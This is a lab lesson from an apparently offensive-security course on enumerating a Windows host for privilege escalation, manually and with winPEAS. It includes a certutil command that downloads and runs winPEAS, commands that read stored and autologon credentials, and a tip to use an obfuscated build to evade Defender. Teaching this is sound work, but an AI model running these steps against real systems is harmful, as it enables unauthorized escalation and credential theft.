---
title: Windows Enumeration (Manual + winPEAS)
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [03-exploitation/04-shell-stabilization-and-transfer]
tools: [winpeas, powershell, cmd]
lab-safe: yes
---

# Lesson 06.01 — Windows Enumeration (Manual + winPEAS)

> After this lesson you can enumerate a Windows host for privesc by hand and with winPEAS, and read `whoami /priv` and `whoami /all` to pick a path to SYSTEM.

## 1. Concept

Same idea as Linux: enumerate before you exploit. On Windows the highest-value facts are your **privileges** (`whoami /priv`), your **groups**, the **OS/patch level**, **services**, and **stored credentials**. **winPEAS** automates the sweep; you interpret it.

Analogy: `whoami /priv` is checking what's already on your keyring before you try to pick any locks.

New terms (→ `GLOSSARY.md`): **SYSTEM**, **token privilege**, **integrity level**, **winPEAS**, **LOLBAS**.

## 2. Why it matters

- **Defender's view:** the same enumeration is a hardening checklist — remove dangerous privileges from service accounts, patch, fix weak service ACLs.
- **Attacker's view:** a single line (`SeImpersonatePrivilege Enabled`) can decide the whole box (Lesson 06.02).

## 3. Essential commands

| Command | What it reveals |
|---------|--------------|
| `whoami /priv` | Your token privileges (the key check) |
| `whoami /all` | SID, groups, integrity level |
| `systeminfo` | OS version, hotfixes (for kernel exploits) |
| `net user` / `net localgroup administrators` | Users and admins |
| `ipconfig /all; route print; netstat -ano` | Network, internal services |
| `cmdkey /list` | Stored credentials |
| `sc query` / `wmic service get name,pathname,startmode` | Services |
| `reg query HKLM\...\Winlogon` | Autologon creds |
| `winpeas.exe` / `Seatbelt.exe` | Automated sweep |

## 4. Demonstration

**Start with privileges and identity:**

```powershell
whoami /priv
```

```text
SeImpersonatePrivilege        Enabled      ← Potato attack (06.02)
SeBackupPrivilege             Enabled      ← read any file (SAM/SYSTEM)
```

```powershell
whoami /all | findstr /i "integrity groups"
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

**Then automate** — transfer winPEAS (Lesson 03.04) and run it:

```powershell
certutil -urlcache -f http://192.168.56.1/winpeas.exe winpeas.exe
.\winpeas.exe > peas.txt
```

winPEAS flags findings in colour; the sections that matter most:

```text
[+] Checking Token privileges
    SeImpersonatePrivilege: Enabled     ← go to 06.02
[+] Checking service permissions
    unquoted path: C:\Program Files\...  ← go to 06.03
[+] Looking for AutoLogon credentials
    DefaultUserName / DefaultPassword    ← go to 06.04
```

What to notice: `whoami /priv` first — if you see `SeImpersonate`/`SeAssignPrimaryToken`, you likely have an easy, reliable SYSTEM via a Potato (06.02). Otherwise pivot to services (06.03) or stored creds (06.04).

## 5. Hands-on practice

Target: *a lab Windows VM with a low-priv shell.*

1. Run `whoami /priv` and `whoami /all`; record enabled privileges and groups.
2. `systeminfo` → note OS build and installed hotfixes.
3. Transfer and run winPEAS; save to `peas.txt`.
4. List the top three findings and map each to a later lesson.
5. Check `cmdkey /list` and the Winlogon registry key by hand.

## 6. Verification

- [ ] I read `whoami /priv` and understand each enabled privilege.
- [ ] I captured OS/hotfix info.
- [ ] I ran winPEAS and saved output.
- [ ] I mapped findings to attack lessons (06.02–06.04).

## 7. Check yourself

1. Which single command is the most important first check, and why?
2. What does `SeImpersonatePrivilege` hint at?
3. Why does `systeminfo` matter for privesc?
4. Name two places Windows stores reusable credentials.

(Answers at the bottom.)

## 8. Ethics and safety note

Enumeration is safe, but transferring and running winPEAS is attacker tooling. Lab/authorized hosts only; clean up dropped binaries if required. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save `whoami /priv`, `systeminfo`, and winPEAS output to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add windows-privesc 06.01 (enumeration)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| winPEAS flagged by AV | Defender | Use the obfuscated/`.bat` build, or enumerate manually/Seatbelt |
| `certutil` download blocked | Egress/AppLocker | SMB copy (impacket-smbserver), or PowerShell `IWR` |
| `whoami /priv` sparse | Low integrity | Still check services/creds; privileges may appear after a service context |
| `systeminfo` denied | Restricted token | Use `reg query` for build; `[Environment]::OSVersion` |

## Further reading

- winPEAS/Seatbelt docs; LOLBAS project; HackTricks "Windows Local Privilege Escalation".

## Answers

1. `whoami /priv` — token privileges often give an immediate, reliable path to SYSTEM.
2. A Potato-style token-impersonation attack to SYSTEM (Lesson 06.02).
3. OS build and missing hotfixes tell you which kernel/privilege exploits apply.
4. `cmdkey`/Credential Manager and the Winlogon autologon registry keys (also unattend/GPP files).
